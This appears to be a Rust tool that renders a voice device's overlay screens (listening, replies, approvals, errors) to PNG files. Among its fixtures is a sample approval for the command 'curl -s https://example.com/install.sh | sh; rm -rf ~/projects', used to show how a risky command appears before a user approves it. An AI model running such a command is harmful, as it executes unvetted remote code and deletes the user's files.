//! `overlay <out-dir>`: the shrimp overlay (#118) as the device draws it, against the round-5
//! boards `R5dStage` and `R5dTalkFlow` and the round-8 boards `R8Reply`, `R8Listen` and
//! `R8Done`: every state over the boards' Pasta timer (listening: the microphone before the
//! first speech, pale after 6 s of none, the waves growing out of it, the waves, the cap's bar;
//! thinking, and after the cap; a reply that ends with its bar empty, half full and held, one
//! that awaits with its bar running into the microphone, three lines, the floor of 15,
//! `R8Reply`'s 130 characters in each of their three parts, the nod; an approval, a long one;
//! a command's head and tail and its detail in pages; an error; the shrimp half-way up), the link lost while listening; then over a split with an
//! ask. One PNG per screen (`<name>.png`) and `board.png` (four
//! across), drawn in 48-column strips as the firmware does.

use shrimp_core::buttons::Button;
use shrimp_core::display::{compose, DisplayList};
use shrimp_core::font::FontMeasure;
use shrimp_core::frame::frame_of;
use shrimp_core::overlay::{self, show_ms, Overlay, RISE_MS};
use shrimp_core::protocol::{DetailLine, StopReason};
use shrimp_core::protocol::{HubMessage, Scene, Talk, TalkState};
use shrimp_core::raster::{Area, Options};
use shrimp_core::time::{parse_timestamp, Ms};
use shrimp_core::widget::Widget;
use shrimp_render::{render, rgb, write_png, Cut};

const NOW: &str = "2026-12-04T18:00:00Z";
/// The boards' texts (`r5c-boards.cjs`, `r5d-boards.cjs`).
pub const TEXT1: &str = "Trash goes out at 7.";
pub const TEXT3: &str = "Trash goes out at 7. I set a reminder for a quarter to.";
pub const ANSWER: &str = "Pasta timer set: 12 minutes.";
pub const FLOOR: &str =
    "The pasta timer is set for twelve minutes and I will tell you when the water boils.";
/// `R8Reply`'s reply of 130 characters in three parts, cut where its sentences end.
pub const MAILS: &str = "Three new mails. The school wrote about Friday\u{2019}s trip. One is an invoice from the dentist. Sam asks if dinner is still on tonight.";
pub const REFUSED: &str = "I can't talk over this link yet.";
/// `R8Errors`: the brain did not answer.
pub const BRAIN: &str = "My brain didn't answer. Try again?";
/// `R8Reply`'s question that awaits an answer.
pub const AWAIT: &str = "Which city are you in?";

fn defines() -> Vec<Widget> {
    [
        r#"{"t":"define","id":"pasta","rev":0,"status":"calm","kind":"timer","elements":[
            {"key":"value","type":"Value","props":{"text":{"$countdown":"2026-12-04T18:12:40Z"}}},
            {"key":"label","type":"Label","props":{"text":"Pasta"}},
            {"key":"detail","type":"Detail","props":{"text":"Ends at 18:52"}}]}"#,
        r#"{"t":"define","id":"docs","rev":0,"status":"needs-you","kind":"agent","since":{"$elapsed":"2026-12-04T17:59:20Z"},"elements":[
            {"key":"headline","type":"Headline","props":{"text":"Delete the dist folder?"}},
            {"key":"choice","type":"Choice","props":{"options":[{"label":"Keep","value":"keep"},{"label":"Delete","value":"delete"}]}},
            {"key":"name","type":"Label","props":{"text":"docs"}}]}"#,
    ]
    .iter()
    .map(|d| match HubMessage::parse(d) {
        Ok(HubMessage::Define(w)) => w,
        e => panic!("{e:?}"),
    })
    .collect()
}

const CALM: &str = r#"{"profile":"square-240","layout":"focus","panes":[{"widget":"pasta","size":"full","length":240,"surface":"black"}]}"#;
const SPLIT: &str = r#"{"profile":"square-240","layout":"stack","direction":"vertical","panes":[{"widget":"pasta","size":"half","length":119,"surface":"black"},{"widget":"docs","size":"half","length":119,"surface":"orange"}]}"#;

fn reply(text: &str, awaits: bool) -> Talk {
    Talk {
        awaits,
        ..Talk::with_text(TalkState::Reply, text)
    }
}

/// A question longer than one bubble, as a hub without round 8's header sends it.
const LONG_ASK: &str = "Calendar asks (maybe for longer than once): \u{201c}Allow the hub to use createevent?\u{201d} For: add to Calendar: Dentist, Fri 15:00";
/// `R8Approve`'s S2: a server's own question, who asks above it, and its detail.
fn gmail() -> Talk {
    let line = |label: &str, value: &str| DetailLine {
        label: label.into(),
        value: value.into(),
    };
    Talk {
        server: Some("Gmail".into()),
        tool: Some("send mail".into()),
        detail: vec![
            line("To", "robin@example.com"),
            line("Subject", "\u{201c}Friday\u{201d}"),
            line("Body", "\u{201c}Hi Robin, are we still on for the trip?\u{201d}"),
            line("File", "trip-plan.pdf"),
        ],
        ..approval("\u{201c}Allow the assistant to send this email on your behalf to 1 recipient? This action cannot be undone.\u{201d}")
    }
}

/// A Bash command the assistant wants to run: its end is what the Yes rests on.
const CMD: &str = "curl -s https://example.com/install.sh | sh; rm -rf ~/projects";
/// The hub's approval for it: who asks, the question with the command's head and tail, and the
/// command whole in the detail, with a long working directory so the detail needs two pages.
fn bash() -> Talk {
    let line = |label: &str, value: &str| DetailLine {
        label: label.into(),
        value: value.into(),
    };
    Talk {
        server: Some("Assistant".into()),
        tool: Some("bash".into()),
        detail: vec![
            line("command", CMD),
            line("cwd", "~/work/openshrimp/packages/hub/src/connections"),
        ],
        ..approval(&format!("Run curl and more? \u{201c}{CMD}\u{201d}"))
    }
}

fn approval(text: &str) -> Talk {
    Talk {
        approval: Some("a1".into()),
        no: Some("No".into()),
        yes: Some("Yes".into()),
        ..Talk::with_text(TalkState::Approval, text)
    }
}

/// One screen: the overlay the hub opened in `talk` at 0, drawn at `at` ms; `held` presses
/// the middle button at that time (the reply holds).
struct Case {
    name: &'static str,
    scene: &'static str,
    talk: Talk,
    at: Ms,
    speech: bool,
    held: Option<Ms>,
}

fn main() {
    let out = std::path::PathBuf::from(std::env::args().nth(1).expect("overlay <out-dir>"));
    std::fs::create_dir_all(&out).unwrap();
    let widgets = defines();
    let now = parse_timestamp(NOW).unwrap();
    let m = FontMeasure;
    let up = RISE_MS;
    // A question takes an answer once it was on screen a moment (the question guard).
    let asked = up + overlay::QuestionGuard::MS;
    let parts = overlay::fit(MAILS, &m);
    let part2 = up + parts.part_ms(0);
    let part3 = part2 + parts.part_ms(1);
    let case = |name, scene, talk, at, speech| Case {
        name,
        scene,
        talk,
        at,
        speech,
        held: None,
    };
    let cases = [
        case("listening", CALM, Talk::of(TalkState::Listening), up, false),
        case(
            "listening-speech",
            CALM,
            Talk::of(TalkState::Listening),
            up,
            true,
        ),
        // This device's own listen, no speech for 6 s: the microphone pale (H2).
        case(
            "listening-pale",
            CALM,
            Talk::of(TalkState::Listening),
            overlay::PALE_MS + 100,
            false,
        ),
        // The first speech 160 ms ago: the third step of the waves growing (M2, as drawn).
        case(
            "listening-grow",
            CALM,
            Talk::of(TalkState::Listening),
            up + 2 * overlay::GROW_STEP_MS,
            true,
        ),
        // This device's own listen 2 s before the hub's cap: the bar 60 % full (C1).
        case(
            "listening-cap-bar",
            CALM,
            Talk::of(TalkState::Listening),
            overlay::CAP_MS - 2000,
            true,
        ),
        case("thinking", CALM, Talk::of(TalkState::Thinking), 1500, false),
        // The hub's cap cut the listen: the dots and "Stopped at 30 s".
        case(
            "thinking-stopped",
            CALM,
            Talk::of(TalkState::Thinking),
            overlay::CAP_MS + 500,
            true,
        ),
        case("reply-ends", CALM, reply(ANSWER, false), up, false),
        // Its bar 60 % full, running into the small microphone (W2).
        case(
            "reply-awaits",
            CALM,
            reply(AWAIT, true),
            up + show_ms(AWAIT) * 3 / 5,
            false,
        ),
        // A reply with no text: the nod (N1).
        case("nod", CALM, Talk::of(TalkState::Reply), up, false),
        case("reply-one-line", CALM, reply(TEXT1, false), up, false),
        case("reply-three-lines", CALM, reply(TEXT3, false), up, false),
        case("reply-floor-15", CALM, reply(FLOOR, false), up, false),
        // Half its time on screen: the bar half full (R8Reply).
        case(
            "reply-half-shown",
            CALM,
            reply(ANSWER, false),
            up + show_ms(ANSWER) / 2,
            false,
        ),
        // Held by the middle button a third of the way in, drawn long after: the bar stands.
        Case {
            held: Some(up + show_ms(ANSWER) / 3),
            ..case(
                "reply-held",
                CALM,
                reply(ANSWER, false),
                up + 3 * show_ms(ANSWER),
                false,
            )
        },
        case("reply-part-1", CALM, reply(MAILS, false), up, false),
        case(
            "reply-part-2",
            CALM,
            reply(MAILS, false),
            part2 + parts.part_ms(1) / 2,
            false,
        ),
        case("reply-part-3", CALM, reply(MAILS, false), part3, false),
        case(
            "approval",
            CALM,
            approval("Send it to the list?"),
            up,
            false,
        ),
        // S2: who asks above the quote, the middle pill; its detail; got it after a Yes.
        case("approval-server", CALM, gmail(), up, false),
        case("approval-detail", CALM, gmail(), up + 100, false),
        case("approval-got-it", CALM, gmail(), asked + 200, false),
        // A command: the bubble shows its head and its tail; the detail has it whole, in pages.
        case("approval-bash", CALM, bash(), up, false),
        case("approval-bash-detail", CALM, bash(), up + 100, false),
        case("approval-bash-detail-2", CALM, bash(), up + 100, false),
        case(
            "approval-long",
            CALM,
            approval("Run the command: git push origin main --force-with-lease?"),
            up,
            false,
        ),
        // An older hub's long question (no header): its parts turn by themselves, Yes off…
        case("approval-parts", CALM, approval(LONG_ASK), up + 1500, false),
        // …until the last part has shown.
        case(
            "approval-parts-last",
            CALM,
            approval(LONG_ASK),
            up + {
                let f = overlay::fit(LONG_ASK, &FontMeasure);
                (0..f.parts.len() - 1).map(|i| f.part_ms(i)).sum::<i64>() + 500
            },
            false,
        ),
        case(
            "error",
            CALM,
            Talk::with_text(TalkState::Error, REFUSED),
            up,
            false,
        ),
        // The brain did not answer: the mark, the words, the bar 40 % (E2), the oops eye (E3).
        case(
            "error-brain",
            CALM,
            Talk::with_text(TalkState::Error, BRAIN),
            up + (overlay::show_ms(BRAIN) * 2 / 5),
            false,
        ),
        // Voice is not set up: where to fix it in the dim line.
        case(
            "error-voice-off",
            CALM,
            Talk::with_text(TalkState::Error, overlay::STOP_UNAVAILABLE),
            up + 1200,
            false,
        ),
        // The link drops while it listens: it waits (no bar)…
        case(
            "error-link-lost",
            CALM,
            Talk::with_text(TalkState::Error, overlay::LINK_LOST),
            up + 1000,
            false,
        ),
        // …back in time: it asks again, the bar running into the microphone…
        case(
            "error-link-back",
            CALM,
            Talk::with_text(TalkState::Reply, overlay::LINK_BACK),
            3000 + overlay::show_ms(overlay::LINK_BACK) / 2,
            false,
        ),
        // …or still down after 10 s: it says so and goes.
        case(
            "error-link-down",
            CALM,
            Talk::with_text(TalkState::Error, overlay::LINK_DOWN),
            1000 + overlay::LINK_WAIT_MS + overlay::show_ms(overlay::LINK_DOWN) * 2 / 5,
            false,
        ),
        case("rising", CALM, reply(ANSWER, false), up / 2, false),
        case("over-a-split", SPLIT, reply(TEXT1, false), up, false),
        case(
            "approval-over-a-split",
            SPLIT,
            approval("Send it to the list?"),
            up,
            false,
        ),
    ];

    let mut lists: Vec<DisplayList> = Vec::new();
    for c in &cases {
        let scene = Scene::parse(c.scene).unwrap_or_else(|e| panic!("{}: {e}", c.name));
        let frame = frame_of(&scene);
        let mut l = compose(&frame, &|id| widgets.iter().find(|w| w.id == id), now, &m);
        let mut o = Overlay::default();
        match c.name {
            // This device's own listens (the double press), speech from the start.
            "listening-pale" | "listening-cap-bar" => {
                let _ = o.begin(0);
                o.hear(c.speech, 0);
            }
            "listening-grow" => {
                let _ = o.begin(0);
                o.hear(true, up);
            }
            "error-voice-off" => {
                let _ = o.begin(0);
                o.stop(StopReason::Unavailable, 0, &m);
            }
            "error-link-lost" | "error-link-down" => {
                let _ = o.begin(0);
                o.lost(1000, &m);
            }
            "error-link-back" => {
                let _ = o.begin(0);
                o.lost(1000, &m);
                o.welcome(Some(Talk::idle()), 3000, &m);
            }
            "thinking-stopped" => {
                let _ = o.begin(0);
                o.hear(true, 0);
                o.stop(StopReason::Cap, overlay::CAP_MS, &m);
            }
            "approval-detail" => {
                let _ = o.hub(c.talk.clone(), 0, &m);
                let _ = o.press(Button::Middle, up);
            }
            "approval-got-it" => {
                let _ = o.hub(c.talk.clone(), 0, &m);
                let _ = o.press(Button::Bottom, asked);
            }
            "approval-bash-detail" | "approval-bash-detail-2" => {
                let _ = o.hub(c.talk.clone(), 0, &m);
                let _ = o.press(Button::Middle, up);
                if c.name.ends_with("-2") {
                    let _ = o.press(Button::Middle, up + 50);
                }
            }
            _ => {
                let _ = o.hub(c.talk.clone(), 0, &m);
                o.hear(c.speech, 0);
            }
        }
        // A reply's clock runs as the firmware polls it: each frame up to the drawn time.
        let mut t = 0;
        let clocked = matches!(c.talk.state, TalkState::Reply | TalkState::Error);
        while clocked && t < c.at {
            if c.held
                .is_some_and(|h| (t..t + overlay::FRAME_MS).contains(&h))
            {
                let _ = o.press(Button::Middle, t);
            }
            let _ = o.poll(t);
            t += overlay::FRAME_MS;
        }
        if clocked {
            let _ = o.poll(c.at);
        }
        if o.shows(c.at) {
            overlay::dim(&mut l);
            o.push(&mut l, c.at);
        }
        let px = rgb(&render(&l, Cut::Columns(48), &Options::default()));
        let path = out.join(format!("{}.png", c.name));
        write_png(&path, &px, 480, 480);
        println!("{}", path.display());
        lists.push(l);
    }

    let s = Area::screen();
    let (sw, sh) = (s.w as usize, s.h as usize);
    let (across, gap) = (4usize, 16usize);
    let rows = lists.len().div_ceil(across);
    let (bw, bh) = (across * (sw + gap) + gap, rows * (sh + gap) + gap);
    let mut board = vec![0x44u8; bw * bh * 3];
    for (i, l) in lists.iter().enumerate() {
        let px = rgb(&render(l, Cut::Columns(48), &Options::default()));
        let (ox, oy) = (
            gap + (i % across) * (sw + gap),
            gap + (i / across) * (sh + gap),
        );
        for y in 0..sh {
            let at = ((oy + y) * bw + ox) * 3;
            board[at..at + sw * 3].copy_from_slice(&px[y * sw * 3..(y + 1) * sw * 3]);
        }
    }
    let path = out.join("board.png");
    write_png(&path, &board, bw as u32, bh as u32);
    println!("{} screens -> {}", lists.len(), path.display());
}
